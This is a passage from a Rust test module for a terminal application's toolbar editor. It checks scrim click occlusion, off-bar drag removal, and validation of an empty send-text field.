                kind: ToolbarItemKind::Separator,
            },
            Some(0),
        );
        let behind_hits = Rc::new(Cell::new(0usize));
        let parent_hits = Rc::new(Cell::new(0usize));
        let behind_chk = behind_hits.clone();
        let parent_chk = parent_hits.clone();

        let (host, vcx): (_, &mut VisualTestContext) = cx.add_window_view(|_, cx| {
            let ed = cx.new(|cx| {
                ToolbarEditor::new(
                    initial,
                    Vec::new(),
                    Vec::new(),
                    Palette::from_theme(&nekoterm_store::theme::builtin_themes()[0]),
                    cx,
                )
            });
            ScrimHost {
                ed,
                behind_hits,
                parent_hits,
            }
        });
        vcx.simulate_resize(size(px(1200.0), px(700.0)));
        vcx.run_until_parked();
        vcx.update(|w, _| w.refresh());
        vcx.run_until_parked();

        // Click on the scrim outside the centered 900px card: neither behind nor parent receives it.
        let scrim_pt = point(px(30.0), px(100.0));
        vcx.simulate_mouse_down(scrim_pt, MouseButton::Left, Modifiers::none());
        vcx.simulate_mouse_up(scrim_pt, MouseButton::Left, Modifiers::none());
        vcx.simulate_mouse_down(scrim_pt, MouseButton::Right, Modifiers::none());
        vcx.simulate_mouse_up(scrim_pt, MouseButton::Right, Modifiers::none());
        vcx.run_until_parked();
        assert_eq!(behind_chk.get(), 0, "scrim must occlude elements behind it");
        assert_eq!(
            parent_chk.get(),
            0,
            "scrim must stop mouse_down propagation to ancestors"
        );

        // Dragging a bar item onto the scrim still drops off the bar and removes it.
        let src_pt = point(px(10.0), px(10.0));
        vcx.simulate_mouse_down(src_pt, MouseButton::Left, Modifiers::none());
        vcx.simulate_mouse_move(
            point(px(24.0), px(10.0)),
            MouseButton::Left,
            Modifiers::none(),
        );
        vcx.simulate_mouse_move(scrim_pt, MouseButton::Left, Modifiers::none());
        vcx.run_until_parked();
        vcx.simulate_mouse_up(scrim_pt, MouseButton::Left, Modifiers::none());
        vcx.run_until_parked();
        host.read_with(vcx, |h, app| {
            assert!(
                h.ed.read(app).config().find_item("drag-rm").is_none(),
                "off-bar drop onto scrim must still remove item"
            );
        });
    }

    #[cfg(not(windows))]
    #[gpui::test]
    fn emit_done_rejects_when_send_text_field_is_empty_or_invalid(cx: &mut gpui::TestAppContext) {
        let mut initial = ToolbarConfig::default();
        initial.add_item(
            ToolbarItem {
                id: "st-1".into(),
                kind: ToolbarItemKind::Button {
                    action: Action::SendText {
                        text: "echo old".into(),
                        enter: true,
                    }
                    .text(),
                    icon: None,
                    label: Some("Send".into()),
                    tooltip: None,
                },
            },
            None,
        );

        let ed = cx.new(|cx| {
            ToolbarEditor::new(
                initial,
                Vec::new(),
                Vec::new(),
                Palette::from_theme(&nekoterm_store::theme::builtin_themes()[0]),
                cx,
            )
        });

        let done_count = std::rc::Rc::new(std::cell::Cell::new(0usize));
        let done_c = done_count.clone();
        cx.update(|cx| {
            cx.subscribe(&ed, move |_, ev, _| {
                if matches!(ev, ToolbarEditorEvent::Done { .. }) {
                    done_c.set(done_c.get() + 1);
                }
            })
            .detach();
        });

        ed.update(cx, |e, cx| {
            e.select_item(Some("st-1".into()), cx);
            e.send_text_field.update(cx, |f, cx| {
                f.set_text("", cx);
                cx.emit(FieldEvent::Changed);
            });
        });
        cx.run_until_parked();

        ed.update(cx, |e, cx| {
            assert!(
                e.validation_error.is_some(),
                "clearing send_text_field must set validation_error"
            );
            e.emit_done(cx);
        });
        assert_eq!(
            done_count.get(),
            0,
            "emit_done must not save stale SendText when send_text_field is empty"
        );

        // Even if validation_error was cleared externally, emit_done re-validates send_text_field.
        ed.update(cx, |e, cx| {
            e.validation_error = None;
            e.emit_done(cx);
            assert!(e.validation_error.is_some());
        });
        assert_eq!(done_count.get(), 0);
    }

    #[cfg(not(windows))]
    #[gpui::test]
    fn toggling_send_enter_while_send_text_field_empty_does_not_resurrect_stale_text(
        cx: &mut gpui::TestAppContext,
    ) {
        let mut initial = ToolbarConfig::default();
        initial.add_item(
            ToolbarItem {
                id: "st-1".into(),
                kind: ToolbarItemKind::Button {
                    action: Action::SendText {
                        text: "echo old".into(),
                        enter: true,
                    }
                    .text(),
                    icon: None,
                    label: Some("Send".into()),
                    tooltip: None,
                },
            },
            None,
        );

        let ed = cx.new(|cx| {
            ToolbarEditor::new(
                initial,
                Vec::new(),
                Vec::new(),
                Palette::from_theme(&nekoterm_store::theme::builtin_themes()[0]),
                cx,
            )
        });

        ed.update(cx, |e, cx| {
            e.select_item(Some("st-1".into()), cx);
            e.send_text_field.update(cx, |f, cx| {
                f.set_text("", cx);
                cx.emit(FieldEvent::Changed);
            });
        });
        cx.run_until_parked();

        ed.update(cx, |e, cx| {
            assert!(e.validation_error.is_some());
            e.toggle_send_enter(true, cx);
            assert!(
                e.validation_error.is_some(),
                "toggling Press Enter must not clear validation_error when send_text_field is empty"
            );
            let item = e.config().find_item("st-1").expect("item exists");
            assert_eq!(
                item.kind,
                ToolbarItemKind::Button {
                    action: Action::SendText {
                        text: "echo old".into(),
                        enter: true,
                    }
                    .text(),
                    icon: None,
                    label: Some("Send".into()),
                    tooltip: None,
                },
                "toggling Press Enter must not mutate enter flag while input is invalid"
            );
        });
    }
}
